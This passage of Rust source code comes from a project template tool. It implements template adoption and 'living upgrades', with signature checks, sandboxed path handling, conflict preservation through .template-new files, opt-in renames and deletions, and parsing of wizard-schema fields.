                    let diff_preview = build_concise_unified_diff(rel_posix, &cur_bytes, &rendered);
                    conflicted_files.push(TemplateConflictItem {
                        path: rel_posix.clone(),
                        new_file_path: new_rel.clone(),
                        diff_preview,
                    });
                    conflict_warnings.push(format!(
                        "采纳冲突：`{rel_posix}` 已存在且与模板不同，已写入 `{new_rel}`；确认后传入 accept_conflicts（回滚：checkpoint restore --id {}）",
                        safety_cp.checkpoint_id
                    ));
                }
            } else {
                let mode = parsed.scaffold_modes.get(rel_posix).copied();
                atomic_write_bytes_in_sandbox_with_mode(
                    &canonical_root,
                    rel_posix,
                    &rendered,
                    mode,
                )?;
                lock.managed_files
                    .insert(rel_posix.clone(), sha256_hex(&rendered));
                updated_files.push(rel_posix.clone());
            }
        }

        lock.updated_at = Utc::now().to_rfc3339();
        if !fully_applied {
            lock.pending_target_version = Some(parsed.report.manifest.version.clone());
        }
        let lock_bytes = format!("{}\n", serde_json::to_string_pretty(&lock)?);
        atomic_write_bytes_in_sandbox(&canonical_root, TEMPLATE_LOCK_FILE, lock_bytes.as_bytes())?;

        Ok(TemplateUpgradeReport {
            template_id: parsed.report.manifest.template_id.clone(),
            from_version: "0.0.0-adopt".to_string(),
            to_version: parsed.report.manifest.version.clone(),
            safety_checkpoint_id: safety_cp.checkpoint_id.clone(),
            updated_files,
            preserved_user_files: Vec::new(),
            conflict_warnings,
            conflicted_files,
            pending_managed_paths: Vec::new(),
            fully_applied,
            removed_managed_paths: Vec::new(),
            deleted_files: Vec::new(),
            pending_renames: Vec::new(),
            renamed_files: Vec::new(),
        })
    })();

    match adopt_outcome {
        Ok(report) => Ok(report),
        Err(e) => Err(recover_after_template_mutation_failure(
            &canonical_root,
            &safety_cp.checkpoint_id,
            e,
            "模板采纳",
        )),
    }
}

/// Perform a living upgrade on an imported project using safe defaults (preserving user-modified files
/// and requiring explicit opt-in for newly introduced managed paths).
pub fn upgrade_template(
    project_root: &Path,
    tplpkg_path: &Path,
) -> Result<TemplateUpgradeReport, PmError> {
    upgrade_template_with_options(project_root, tplpkg_path, &TemplateUpgradeOptions::default())
}

/// Perform a living upgrade on an imported project with conflict acceptance, opt-in new managed paths,
/// managed path deletions, declarative renames, and saved/overridden wizard answers.
pub fn upgrade_template_with_options(
    project_root: &Path,
    tplpkg_path: &Path,
    opts: &TemplateUpgradeOptions,
) -> Result<TemplateUpgradeReport, PmError> {
    let canonical_root = fs::canonicalize(project_root)?;
    let lock_path = canonical_root.join(TEMPLATE_LOCK_FILE);
    let lock_raw = fs::read_to_string(&lock_path)
        .map_err(|_| PmError::NotFound("当前项目缺少 .template-lock.json，无法执行模板平滑升级".to_string()))?;
    let mut lock: TemplateLock = serde_json::from_str(&lock_raw)?;
    ensure_template_schema_version_1x(&lock.schema_version, ".template-lock.json")?;

    let proj_raw = fs::read_to_string(canonical_root.join("wpmmcc.json"))?;
    let project: WpmmccProject = serde_json::from_str(&proj_raw)?;

    let parsed = inspect_archive_file(tplpkg_path)?;
    if !parsed.report.safe_to_import {
        return Err(PmError::SecurityBlocked(format!(
            "新模板包安全预检未通过: {}",
            parsed.report.safety_warnings.join("; ")
        )));
    }
    if lock.template_id != parsed.report.manifest.template_id {
        return Err(PmError::SecurityBlocked(format!(
            "模板来源不匹配：当前项目源自 `{}`，禁止使用不同模板 `{}` 升级",
            lock.template_id, parsed.report.manifest.template_id
        )));
    }
    // IMP-10: never trust editable lock `origin_kind` for official exemption.
    // Exemption requires index/signed origin (`trusted_official_origin`) or explicit allow_signer_change.
    if opts.enforce_same_signer && !opts.allow_signer_change && !opts.trusted_official_origin {
        match (
            lock.signer_public_key_b64.as_deref(),
            parsed.report.signer_public_key_b64.as_deref(),
        ) {
            // Signed baseline must not silently accept an unsigned package (downgrade).
            (Some(_locked_pk), None) => {
                return Err(PmError::SecurityBlocked(
                    "升级模板包未包含数字签名/签名公钥，与当前项目已锁定的作者公钥不一致（如确认换签或改用未签名包请开启允许换签后重试）"
                        .to_string(),
                ));
            }
            (Some(locked_pk), Some(next_pk)) if locked_pk != next_pk => {
                return Err(PmError::SecurityBlocked(
                    "升级模板包的签名公钥与当前项目锁定的作者公钥不一致（如确认作者更换密钥请开启允许换签后重试）"
                        .to_string(),
                ));
            }
            // Unsigned → first signer must be human-confirmed (allow_signer_change).
            (None, Some(_)) => {
                return Err(PmError::SecurityBlocked(
                    "当前项目尚未锁定签名公钥，升级包首次引入签名者需要人工确认（请开启允许换签/确认首签后重试）"
                        .to_string(),
                ));
            }
            _ => {}
        }
    }

    let mut merged_answers = lock.wizard_answers.clone();
    for (k, v) in &opts.wizard_answers {
        merged_answers.insert(k.clone(), v.clone());
    }
    let effective_answers = resolve_and_validate_wizard_answers(
        &parsed.report.wizard_fields,
        &merged_answers,
        &project.name,
        &project.slug,
    )?;

    let from_version = lock.template_version.clone();
    let to_version = parsed.report.manifest.version.clone();

    // IMP-05: re-filter lock managed set so a poisoned prior lock cannot keep business paths managed.
    let lock_managed: BTreeSet<String> = if lock.managed_files.is_empty() {
        default_managed_paths().into_iter().collect()
    } else {
        lock.managed_files
            .keys()
            .filter(|p| is_safe_template_manageable_path(p))
            .cloned()
            .collect()
    };
    let unsafe_lock_managed: Vec<String> = lock
        .managed_files
        .keys()
        .filter(|p| !is_safe_template_manageable_path(p))
        .cloned()
        .collect();
    let requested_managed: BTreeSet<String> =
        parsed.report.manifest.managed_paths.iter().cloned().collect();
    let accept_conflicts_set: BTreeSet<&str> =
        opts.accept_conflicts.iter().map(String::as_str).collect();
    let accept_new_set: BTreeSet<&str> = opts
        .accept_new_managed_paths
        .iter()
        .map(String::as_str)
        .collect();
    let accept_delete_set: BTreeSet<&str> = opts
        .accept_delete_paths
        .iter()
        .map(String::as_str)
        .collect();
    let accept_renames_set: BTreeSet<&str> =
        opts.accept_renames.iter().map(String::as_str).collect();

    let scaffold_map: BTreeMap<&str, &[u8]> = parsed
        .scaffold_files
        .iter()
        .map(|(p, b)| (p.as_str(), b.as_slice()))
        .collect();

    // Collect declarative renames from manifest (`migrations.renames[]`).
    let mut active_renames: Vec<TemplateRenameRule> = Vec::new();
    let mut rename_from_set: BTreeSet<String> = BTreeSet::new();
    let mut rename_to_set: BTreeSet<String> = BTreeSet::new();
    if let Some(ref mig) = parsed.report.manifest.migrations {
        for r in &mig.renames {
            let from_norm = normalize_safe_rel_path(Path::new(r.from.trim()))?;
            let to_norm = normalize_safe_rel_path(Path::new(r.to.trim()))?;
            if !is_safe_template_manageable_path(&from_norm)
                || !is_safe_template_manageable_path(&to_norm)
            {
                return Err(PmError::SecurityBlocked(format!(
                    "模板迁移重命名越权: `{from_norm}` -> `{to_norm}`"
                )));
            }
            let from_abs = resolve_sandbox_path_no_symlink(&canonical_root, &from_norm)?;
            resolve_sandbox_path_no_symlink(&canonical_root, &to_norm)?;
            resolve_sandbox_path_no_symlink(&canonical_root, &format!("{to_norm}.template-new"))?;
            let has_old_state = lock.managed_files.contains_key(&from_norm) || from_abs.is_file();
            let already_migrated =
                !from_abs.is_file() && lock.managed_files.contains_key(&to_norm);
            if has_old_state && !already_migrated && scaffold_map.contains_key(to_norm.as_str()) {
                rename_from_set.insert(from_norm.clone());
                rename_to_set.insert(to_norm.clone());
                active_renames.push(TemplateRenameRule {
                    from: from_norm,
                    to: to_norm,
                });
            }
        }
    }

    // Identify managed paths removed in the new template version (excluding active rename sources).
    // IMP-05: never treat unsafe lock entries as deletion candidates — drop them from the lock only.
    let mut removed_candidates: Vec<String> = Vec::new();
    for old_path in lock.managed_files.keys() {
        if !is_safe_template_manageable_path(old_path) {
            continue;
        }
        if !requested_managed.contains(old_path) && !rename_from_set.contains(old_path) {
            resolve_sandbox_path_no_symlink(&canonical_root, old_path)?;
            removed_candidates.push(old_path.clone());
        }
    }

    let mut effective_managed: BTreeSet<String> = BTreeSet::new();
    let mut pending_managed_paths: Vec<String> = Vec::new();
    let mut unauthorized_overreach: Vec<String> = Vec::new();

    for path in &requested_managed {
        if rename_to_set.contains(path) {
            // Handled explicitly via active_renames flow below so it isn't double-reported as pending new path.
            continue;
        }
        if lock_managed.contains(path) {
            effective_managed.insert(path.clone());
        } else if is_safe_template_manageable_path(path) {
            if !scaffold_map.contains_key(path.as_str()) {
                continue;
            }
            if accept_new_set.contains(path.as_str()) {
                effective_managed.insert(path.clone());
            } else {
                pending_managed_paths.push(path.clone());
            }
        } else {
            unauthorized_overreach.push(path.clone());
        }
    }

    // Pre-validate every effective managed path (and potential `.template-new` sibling), render
    // in memory, and run post-render structured & recipe validation BEFORE creating checkpoints or writing files.
    struct PreparedUpgradeEntry {
        rel_posix: String,
        rendered: Vec<u8>,
        user_modified_bytes: Option<Vec<u8>>,
    }
    let mut prepared_entries: Vec<PreparedUpgradeEntry> = Vec::new();
    let mut validated_structured_paths: BTreeSet<String> = BTreeSet::new();
    for (rel_posix, raw_content) in &parsed.scaffold_files {
        if !effective_managed.contains(rel_posix) || is_workspace_excluded(rel_posix) {
            continue;
        }
        let target = resolve_sandbox_path_no_symlink(&canonical_root, rel_posix)?;
        resolve_sandbox_path_no_symlink(&canonical_root, &format!("{rel_posix}.template-new"))?;
        let rendered = render_template_file_bytes(
            rel_posix,
            raw_content,
            &project.name,
            &project.slug,
            &parsed.report.wizard_fields,
            &effective_answers,
        )?;
        validate_rendered_structured_file(rel_posix, &rendered)?;
        validated_structured_paths.insert(rel_posix.clone());
        let user_modified_bytes: Option<Vec<u8>> = if target.is_file()
            && let Some(prev_hash) = lock.managed_files.get(rel_posix)
        {
            let cur_bytes = fs::read(&target)?;
            if &sha256_hex(&cur_bytes) != prev_hash && cur_bytes != rendered {
                Some(cur_bytes)
            } else {
                None
            }
        } else {
            None
        };
        prepared_entries.push(PreparedUpgradeEntry {
            rel_posix: rel_posix.clone(),
            rendered,
            user_modified_bytes,
        });
    }

    struct PreparedRenameEntry {
        rule: TemplateRenameRule,
        rendered_to: Vec<u8>,
        old_user_modified_bytes: Option<Vec<u8>>,
        accepted: bool,
    }
    let mut prepared_renames: Vec<PreparedRenameEntry> = Vec::new();
    for r in active_renames {
        let raw_to = scaffold_map
            .get(r.to.as_str())
            .copied()
            .unwrap_or_default();
        let rendered_to = render_template_file_bytes(
            &r.to,
            raw_to,
            &project.name,
            &project.slug,
            &parsed.report.wizard_fields,
            &effective_answers,
        )?;
        validate_rendered_structured_file(&r.to, &rendered_to)?;
        validated_structured_paths.insert(r.to.clone());
        let from_abs = resolve_sandbox_path_no_symlink(&canonical_root, &r.from)?;
        let old_user_modified_bytes = if from_abs.is_file()
            && let Some(prev_hash) = lock.managed_files.get(&r.from)
        {
            let cur_bytes = fs::read(&from_abs)?;
            if &sha256_hex(&cur_bytes) != prev_hash {
                Some(cur_bytes)
            } else {
                None
            }
        } else {
            None
        };
        let arrow = format!("{}->{}", r.from, r.to);
        let accepted = accept_renames_set.contains(r.from.as_str())
            || accept_renames_set.contains(r.to.as_str())
            || accept_renames_set.contains(arrow.as_str());
        prepared_renames.push(PreparedRenameEntry {
            rule: r,
            rendered_to,
            old_user_modified_bytes,
            accepted,
        });
    }

    // R-07: Parse-validate ALL remaining rendered `.json` / `.toml` files across the template in memory
    // BEFORE creating any checkpoint or writing any file to disk.
    for (rel_posix, raw_content) in &parsed.scaffold_files {
        if is_workspace_excluded(rel_posix) || validated_structured_paths.contains(rel_posix) {
            continue;
        }
        let lower = rel_posix.to_ascii_lowercase();
        if !lower.ends_with(".json") && !lower.ends_with(".toml") {
            continue;
        }
        let rendered = render_template_file_bytes(
            rel_posix,
            raw_content,
            &project.name,
            &project.slug,
            &parsed.report.wizard_fields,
            &effective_answers,
        )?;
        validate_rendered_structured_file(rel_posix, &rendered)?;
    }

    let mut post_warnings = Vec::new();
    for entry in &prepared_entries {
        if matches!(
            entry.rel_posix.as_str(),
            "wpmmcc.json" | "workspace.toml" | "run.json"
        ) && !validate_template_recipes(
            &[(entry.rel_posix.clone(), entry.rendered.clone())],
            &mut post_warnings,
        ) {
            return Err(PmError::InvalidParam(format!(
                "模板升级渲染后 `{}` 校验失败: {}",
                entry.rel_posix,
                post_warnings.join("; ")
            )));
        }
    }
    for pr in &prepared_renames {
        if matches!(
            pr.rule.to.as_str(),
            "wpmmcc.json" | "workspace.toml" | "run.json"
        ) && !validate_template_recipes(
            &[(pr.rule.to.clone(), pr.rendered_to.clone())],
            &mut post_warnings,
        ) {
            return Err(PmError::InvalidParam(format!(
                "模板迁移重命名目标 `{}` 校验失败: {}",
                pr.rule.to,
                post_warnings.join("; ")
            )));
        }
    }

    let mut effective_recipes: Vec<(String, Vec<u8>)> = Vec::new();
    let mut has_upgraded_run = false;
    let mut has_upgraded_ws = false;
    for recipe_name in ["wpmmcc.json", "workspace.toml", "run.json"] {
        if let Some(entry) = prepared_entries
            .iter()
            .find(|e| e.rel_posix == recipe_name)
        {
            let will_apply = entry.user_modified_bytes.is_none()
                || accept_conflicts_set.contains(recipe_name);
            if will_apply {
                if recipe_name == "run.json" {
                    has_upgraded_run = true;
                } else if recipe_name == "workspace.toml" {
                    has_upgraded_ws = true;
                }
                effective_recipes.push((recipe_name.to_string(), entry.rendered.clone()));
            }
        }
    }
    if has_upgraded_run && !has_upgraded_ws {
        let disk_ws = canonical_root.join("workspace.toml");
        if disk_ws.is_file()
            && let Ok(ws_bytes) = fs::read(&disk_ws)
            && let Ok(ws_text) = std::str::from_utf8(&ws_bytes)
            && wpmmcc_env_providers::parse_and_validate_workspace_recipe(ws_text).is_ok()
        {
            effective_recipes.push(("workspace.toml".to_string(), ws_bytes));
        }
    }
    if !effective_recipes.is_empty()
        && !validate_template_recipes(&effective_recipes, &mut post_warnings)
    {
        return Err(PmError::InvalidParam(format!(
            "模板升级渲染后配置校验失败: {}",
            post_warnings.join("; ")
        )));
    }

    // PERF-06: prefer incremental checkpoint over managed_paths; fall back to full on failure.
    let mut safety_paths: Vec<String> = lock_managed.iter().cloned().collect();
    for p in &requested_managed {
        if is_safe_template_manageable_path(p) && !safety_paths.iter().any(|x| x == p) {
            safety_paths.push(p.clone());
        }
    }
    let safety_cp = checkpoint::create_upgrade_safety_checkpoint(
        &canonical_root,
        &format!("Auto checkpoint before template upgrade to {to_version}"),
        &safety_paths,
    )?;

    let upgrade_outcome = (|| -> Result<TemplateUpgradeReport, PmError> {
    let mut updated_files = Vec::new();
    let mut conflict_warnings = Vec::new();
    let mut conflicted_files: Vec<TemplateConflictItem> = Vec::new();
    let mut removed_managed_paths: Vec<String> = Vec::new();
    let mut deleted_files: Vec<String> = Vec::new();
    let mut pending_renames: Vec<TemplatePendingRename> = Vec::new();
    let mut renamed_files: Vec<TemplateRenameRule> = Vec::new();

    for path in &unauthorized_overreach {
        conflict_warnings.push(format!(
            "已拦截升级包越权声明的受控路径 `{path}`，已保留用户业务文件不变；如需回滚可执行 wpmmcc-dev checkpoint restore --id {}",
            safety_cp.checkpoint_id
        ));
    }

    for path in &unsafe_lock_managed {
        lock.managed_files.remove(path);
        conflict_warnings.push(format!(
            "已从托管集合移除越权路径 `{path}`（历史锁残留），保留磁盘文件且后续升级不再覆盖；如需回滚可执行 wpmmcc-dev checkpoint restore --id {}",
            safety_cp.checkpoint_id
        ));
    }

    for path in &pending_managed_paths {
        conflict_warnings.push(format!(
            "新版本模板新增受控路径 `{path}`，默认不自动写入；确认接管后请通过 accept_new_managed_paths 授权（回滚命令：wpmmcc-dev checkpoint restore --id {}）",
            safety_cp.checkpoint_id
        ));
    }

    for entry in prepared_entries {
        let rel_posix = &entry.rel_posix;
        let rendered = &entry.rendered;
        let new_rel = format!("{rel_posix}.template-new");

        if let Some(cur_bytes) = entry.user_modified_bytes {
            let existing_mode = resolve_sandbox_path_no_symlink(&canonical_root, rel_posix)
                .ok()
                .and_then(|p| read_file_mode(&p));
            if accept_conflicts_set.contains(rel_posix.as_str()) {
                atomic_write_bytes_in_sandbox_with_mode(
                    &canonical_root,
                    rel_posix,
                    rendered,
                    existing_mode,
                )?;
                let _ = remove_file_in_sandbox(&canonical_root, &new_rel);
                lock.managed_files
                    .insert(rel_posix.clone(), sha256_hex(rendered));
                updated_files.push(rel_posix.clone());
            } else {
                // TL-08: Safe conflict preservation — NEVER overwrite user's file; emit `.template-new` + diff preview!
                atomic_write_bytes_in_sandbox_with_mode(
                    &canonical_root,
                    &new_rel,
                    rendered,
                    existing_mode,
                )?;
                let diff_preview = build_concise_unified_diff(rel_posix, &cur_bytes, rendered);
                conflicted_files.push(TemplateConflictItem {
                    path: rel_posix.clone(),
                    new_file_path: new_rel.clone(),
                    diff_preview,
                });
                conflict_warnings.push(format!(
                    "受控文件 `{rel_posix}` 存在本地改动，已保留原文件并将新模板内容写入 `{new_rel}`；审核后可通过 accept_conflicts 确认覆盖，如需回滚可执行 wpmmcc-dev checkpoint restore --id {}",
                    safety_cp.checkpoint_id
                ));
            }
        } else {
            let existing_mode = resolve_sandbox_path_no_symlink(&canonical_root, rel_posix)
                .ok()
                .and_then(|p| read_file_mode(&p));
            let mode = existing_mode.or_else(|| parsed.scaffold_modes.get(rel_posix).copied());
            atomic_write_bytes_in_sandbox_with_mode(
                &canonical_root,
                rel_posix,
                rendered,
                mode,
            )?;
            let _ = remove_file_in_sandbox(&canonical_root, &new_rel);
            lock.managed_files
                .insert(rel_posix.clone(), sha256_hex(rendered));
            updated_files.push(rel_posix.clone());
        }
    }

    // Execute opt-in managed renames (never silently delete dirty `from` without `accept_conflicts`).
    for pr in prepared_renames {
        let from = &pr.rule.from;
        let to = &pr.rule.to;
        let is_dirty = pr.old_user_modified_bytes.is_some();
        if !pr.accepted {
            pending_renames.push(TemplatePendingRename {
                from: from.clone(),
                to: to.clone(),
                local_modified: is_dirty,
            });
            conflict_warnings.push(format!(
                "模板建议将受控文件 `{from}` 重命名为 `{to}`，默认不自动迁移；确认后请通过 accept_renames 授权（回滚命令：wpmmcc-dev checkpoint restore --id {}）",
                safety_cp.checkpoint_id
            ));
            continue;
        }
        let from_mode = resolve_sandbox_path_no_symlink(&canonical_root, from)
            .ok()
            .and_then(|p| read_file_mode(&p));
        if let Some(cur_bytes) = pr.old_user_modified_bytes {
            let conflict_accepted = accept_conflicts_set.contains(from.as_str())
                || accept_conflicts_set.contains(to.as_str());
            if !conflict_accepted {
                let new_rel = format!("{to}.template-new");
                atomic_write_bytes_in_sandbox_with_mode(
                    &canonical_root,
                    &new_rel,
                    &pr.rendered_to,
                    from_mode,
                )?;
                let diff_preview =
                    build_concise_unified_diff(from, &cur_bytes, &pr.rendered_to);
                conflicted_files.push(TemplateConflictItem {
                    path: from.clone(),
                    new_file_path: new_rel.clone(),
                    diff_preview,
                });
                pending_renames.push(TemplatePendingRename {
                    from: from.clone(),
                    to: to.clone(),
                    local_modified: true,
                });
                conflict_warnings.push(format!(
                    "受控重命名源文件 `{from}` 存在本地改动，已保留原文件并将新内容写入 `{new_rel}`；审核后需同时传入 accept_conflicts 与 accept_renames 完成迁移（回滚命令：wpmmcc-dev checkpoint restore --id {}）",
                    safety_cp.checkpoint_id
                ));
                continue;
            }
        }
        atomic_write_bytes_in_sandbox_with_mode(&canonical_root, to, &pr.rendered_to, from_mode)?;
        let _ = remove_file_in_sandbox(&canonical_root, from)?;
        let _ = remove_file_in_sandbox(&canonical_root, &format!("{to}.template-new"));
        lock.managed_files.remove(from);
        lock.managed_files
            .insert(to.clone(), sha256_hex(&pr.rendered_to));
        updated_files.push(to.clone());
        renamed_files.push(pr.rule);
    }

    // Execute opt-in deletions for managed paths removed upstream (never silently delete dirty files).
    for old_path in removed_candidates {
        let abs = resolve_sandbox_path_no_symlink(&canonical_root, &old_path)?;
        if !abs.is_file() {
            lock.managed_files.remove(&old_path);
            continue;
        }
        let cur_bytes = fs::read(&abs)?;
        let locally_modified = lock
            .managed_files
            .get(&old_path)
            .is_some_and(|prev_hash| &sha256_hex(&cur_bytes) != prev_hash);
        if accept_delete_set.contains(old_path.as_str()) {
            if locally_modified && !accept_conflicts_set.contains(old_path.as_str()) {
                removed_managed_paths.push(old_path.clone());
                conflict_warnings.push(format!(
                    "上游已移除受控文件 `{old_path}`，但检测到本地改动；未传 accept_conflicts 时绝不删除，已保留原文件（回滚命令：wpmmcc-dev checkpoint restore --id {}）",
                    safety_cp.checkpoint_id
                ));
            } else if remove_file_in_sandbox(&canonical_root, &old_path)? {
                lock.managed_files.remove(&old_path);
                deleted_files.push(old_path);
            }
        } else {
            removed_managed_paths.push(old_path.clone());
            conflict_warnings.push(format!(
                "上游模板已移除受控文件 `{old_path}`，默认保留于本地；确认清理后请通过 accept_delete_paths 授权（回滚命令：wpmmcc-dev checkpoint restore --id {}）",
                safety_cp.checkpoint_id
            ));
        }
    }

    let updated_set: BTreeSet<&str> = updated_files.iter().map(String::as_str).collect();
    let preserved_user_files = collect_template_source_files(&canonical_root)?
        .into_iter()
        .map(|(rel, _)| rel)
        .filter(|rel| !updated_set.contains(rel.as_str()) && !rel.ends_with(".template-new"))
        .collect::<Vec<_>>();

    let fully_applied = conflicted_files.is_empty()
        && pending_managed_paths.is_empty()
        && unauthorized_overreach.is_empty()
        && removed_managed_paths.is_empty()
        && pending_renames.is_empty();

    lock.template_id = parsed.report.manifest.template_id;
    lock.wizard_answers = effective_answers;
    if parsed.report.manifest.primary_category.is_some() || parsed.report.manifest.category.is_some() {
        let (p, c) = normalize_template_category_pair(
            parsed.report.manifest.primary_category.as_deref(),
            parsed.report.manifest.category.as_deref(),
        );
        lock.primary_category = Some(p);
        lock.category = Some(c);
    }
    if fully_applied {
        lock.template_version = to_version.clone();
        if let Some(ref next_pk) = parsed.report.signer_public_key_b64 {
            lock.signer_public_key_b64 = Some(next_pk.clone());
        }
        lock.pending_target_version = None;
        lock.pending_managed_paths.clear();
        lock.removed_managed_paths.clear();
        lock.pending_renames.clear();
    } else {
        lock.template_version = from_version.clone();
        lock.pending_target_version = Some(to_version.clone());
        lock.pending_managed_paths = pending_managed_paths.clone();
        lock.removed_managed_paths = removed_managed_paths.clone();
        lock.pending_renames = pending_renames
            .iter()
            .map(|p| TemplateRenameRule {
                from: p.from.clone(),
                to: p.to.clone(),
            })
            .collect();
    }
    lock.source_path = tplpkg_path.to_string_lossy().to_string();
    lock.updated_at = Utc::now().to_rfc3339();
    let lock_bytes = format!("{}\n", serde_json::to_string_pretty(&lock)?);
    atomic_write_bytes_in_sandbox(&canonical_root, TEMPLATE_LOCK_FILE, lock_bytes.as_bytes())?;

    Ok(TemplateUpgradeReport {
        template_id: lock.template_id,
        from_version,
        to_version,
        safety_checkpoint_id: safety_cp.checkpoint_id.clone(),
        updated_files,
        preserved_user_files,
        conflict_warnings,
        conflicted_files,
        pending_managed_paths,
        fully_applied,
        removed_managed_paths,
        deleted_files,
        pending_renames,
        renamed_files,
    })
    })();

    match upgrade_outcome {
        Ok(report) => Ok(report),
        Err(e) => Err(recover_after_template_mutation_failure(
            &canonical_root,
            &safety_cp.checkpoint_id,
            e,
            "模板升级",
        )),
    }
}

fn json_scalar_to_string(val: &serde_json::Value) -> Option<String> {
    match val {
        serde_json::Value::String(s) => Some(s.clone()),
        serde_json::Value::Number(n) => Some(n.to_string()),
        serde_json::Value::Bool(b) => Some(b.to_string()),
        _ => None,
    }
}

fn parse_wizard_field_type(
    obj: &serde_json::Map<String, serde_json::Value>,
    key: &str,
    prefer_field_type_key: bool,
) -> Result<String, String> {
    let val = if prefer_field_type_key {
        obj.get("field_type").or_else(|| obj.get("type"))
    } else {
        obj.get("type").or_else(|| obj.get("field_type"))
    };
    let Some(v) = val else {
        return Ok("string".to_string());
    };
    if v.is_null() {
        return Ok("string".to_string());
    }
    let Some(raw) = v.as_str() else {
        return Err(format!(
            "wizard.schema.json 字段 `{key}` 的 `type` 必须为受支持的类型字符串（仅支持: {}）",
            SUPPORTED_WIZARD_FIELD_TYPES.join(", ")
        ));
    };
    let trimmed = raw.trim();
    if !SUPPORTED_WIZARD_FIELD_TYPES.contains(&trimmed) {
        return Err(format!(
            "wizard.schema.json 字段 `{key}` 的 `type` `{trimmed}` 不受支持（仅支持: {}）",
            SUPPORTED_WIZARD_FIELD_TYPES.join(", ")
        ));
    }
    Ok(trimmed.to_string())
}

fn parse_wizard_default_value(
    obj: &serde_json::Map<String, serde_json::Value>,
    key: &str,
    prefer_default_value_key: bool,
) -> Result<Option<String>, String> {
    let val = if prefer_default_value_key {
        obj.get("default_value").or_else(|| obj.get("default"))
    } else {
        obj.get("default").or_else(|| obj.get("default_value"))
    };
    match val {
        None | Some(serde_json::Value::Null) => Ok(None),
        Some(v) => json_scalar_to_string(v).map(Some).ok_or_else(|| {
            format!("wizard.schema.json 字段 `{key}` 的 `default` 必须为标量值（不支持数组或对象）")
        }),
    }
}

fn parse_wizard_options(
    obj: &serde_json::Map<String, serde_json::Value>,
    key: &str,
    prefer_options_key: bool,
) -> Result<Vec<String>, String> {
    let val = if prefer_options_key {
        obj.get("options").or_else(|| obj.get("enum"))
    } else {
        obj.get("enum").or_else(|| obj.get("options"))
    };
    let Some(v) = val else {
        return Ok(Vec::new());
    };
    if v.is_null() {
        return Ok(Vec::new());
    }
    let Some(arr) = v.as_array() else {
        return Err(format!(
            "wizard.schema.json 字段 `{key}` 的 `options`/`enum` 必须为数组"
        ));
    };
    let mut out = Vec::with_capacity(arr.len());
    for item in arr {
        let Some(s) = json_scalar_to_string(item) else {
            return Err(format!(
                "wizard.schema.json 字段 `{key}` 的 `options`/`enum` 仅允许标量元素"
            ));
        };
        out.push(s);
    }
    Ok(out)
}

fn parse_u32_constraint(
    obj: &serde_json::Map<String, serde_json::Value>,
    snake: &str,
    camel: &str,
    key: &str,
) -> Result<Option<u32>, String> {
    let Some(val) = obj.get(snake).or_else(|| obj.get(camel)) else {
        return Ok(None);
    };
    if val.is_null() {
        return Ok(None);
    }
    let Some(n) = val.as_u64() else {
        return Err(format!(
            "wizard.schema.json 字段 `{key}` 的 `{snake}` 必须为非负整数"
        ));
    };
    u32::try_from(n)
        .map(Some)
        .map_err(|_| format!("wizard.schema.json 字段 `{key}` 的 `{snake}` 超出 u32 范围"))
}

fn parse_f64_constraint(
    obj: &serde_json::Map<String, serde_json::Value>,
    name: &str,
    key: &str,
) -> Result<Option<f64>, String> {
    let Some(val) = obj.get(name) else {
        return Ok(None);
    };
    if val.is_null() {
        return Ok(None);
    }
    let Some(n) = val.as_f64() else {
        return Err(format!(
            "wizard.schema.json 字段 `{key}` 的 `{name}` 必须为数字"
        ));
    };
    if !n.is_finite() {
        return Err(format!(
            "wizard.schema.json 字段 `{key}` 的 `{name}` 必须为有限数字"
        ));
    }
    Ok(Some(n))
}

fn parse_visible_when(
    obj: &serde_json::Map<String, serde_json::Value>,
    key: &str,
) -> Result<Option<WizardVisibleWhen>, String> {
    let Some(val) = obj
        .get("visible_when")
        .or_else(|| obj.get("x-visible-if"))
        .or_else(|| obj.get("show_if"))
    else {
        return Ok(None);
    };
    if val.is_null() {
        return Ok(None);
    }
    let Some(cobj) = val.as_object() else {
        return Err(format!(
            "wizard.schema.json 字段 `{key}` 的 `visible_when` 必须为对象 {{key, equals}}"
        ));
    };
    let cond_key = cobj
        .get("key")
        .or_else(|| cobj.get("field"))
        .and_then(|v| v.as_str())
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .ok_or_else(|| format!("wizard.schema.json 字段 `{key}` 的 `visible_when` 缺少 `key`"))?
        .to_string();
    let equals = cobj
        .get("equals")
        .and_then(json_scalar_to_string)
        .ok_or_else(|| {
            format!("wizard.schema.json 字段 `{key}` 的 `visible_when` 缺少标量 `equals`")
        })?;
    Ok(Some(WizardVisibleWhen {
        key: cond_key,
        equals,
    }))
}

fn build_and_validate_wizard_field(
    obj: &serde_json::Map<String, serde_json::Value>,
    key: String,
    title: String,
    field_type: String,
    default_value: Option<String>,
    options: Vec<String>,
    required: bool,
) -> Result<TemplateWizardField, String> {
    if !SUPPORTED_WIZARD_FIELD_TYPES.contains(&field_type.as_str()) {
        return Err(format!(
            "wizard.schema.json 字段 `{key}` 的 `type` `{field_type}` 不受支持（仅支持: {}）",
            SUPPORTED_WIZARD_FIELD_TYPES.join(", ")
        ));
    }
    if let Some(ref d) = default_value {
        match field_type.as_str() {
            "integer"
                if d.trim().parse::<i64>().is_err()
                    || !d.trim().parse::<f64>().is_ok_and(f64::is_finite) =>
            {
                return Err(format!(
                    "wizard.schema.json 字段 `{key}` (integer) 的默认值 `{d}` 不是有效整数"
                ));
            }
            "number" if !d.trim().parse::<f64>().is_ok_and(f64::is_finite) => {
                return Err(format!(
                    "wizard.schema.json 字段 `{key}` (number) 的默认值 `{d}` 不是有效有限数字"
                ));
            }
            "boolean" if !matches!(d.as_str(), "true" | "false") => {
                return Err(format!(
                    "wizard.schema.json 字段 `{key}` (boolean) 的默认值 `{d}` 必须为 true 或 false"
                ));
            }
            _ => {}
        }
    }
    let pattern = match obj.get("pattern") {
        None | Some(serde_json::Value::Null) => None,
        Some(v) => {
            let pat = v
                .as_str()
                .ok_or_else(|| format!("wizard.schema.json 字段 `{key}` 的 `pattern` 必须为字符串"))?
                .to_string();
            regex::Regex::new(&pat).map_err(|e| {
                format!("wizard.schema.json 字段 `{key}` 的 `pattern` 正则无效: {e}")
            })?;
            Some(pat)
        }
    };
    let min_length = parse_u32_constraint(obj, "min_length", "minLength", &key)?;
    let max_length = parse_u32_constraint(obj, "max_length", "maxLength", &key)?;
    if let (Some(min_l), Some(max_l)) = (min_length, max_length)
        && min_l > max_l
    {
        return Err(format!(
            "wizard.schema.json 字段 `{key}` 约束无效: min_length ({min_l}) > max_length ({max_l})"
        ));
    }
    let minimum = parse_f64_constraint(obj, "minimum", &key)?;
    let maximum = parse_f64_constraint(obj, "maximum", &key)?;
    if let (Some(min_v), Some(max_v)) = (minimum, maximum)
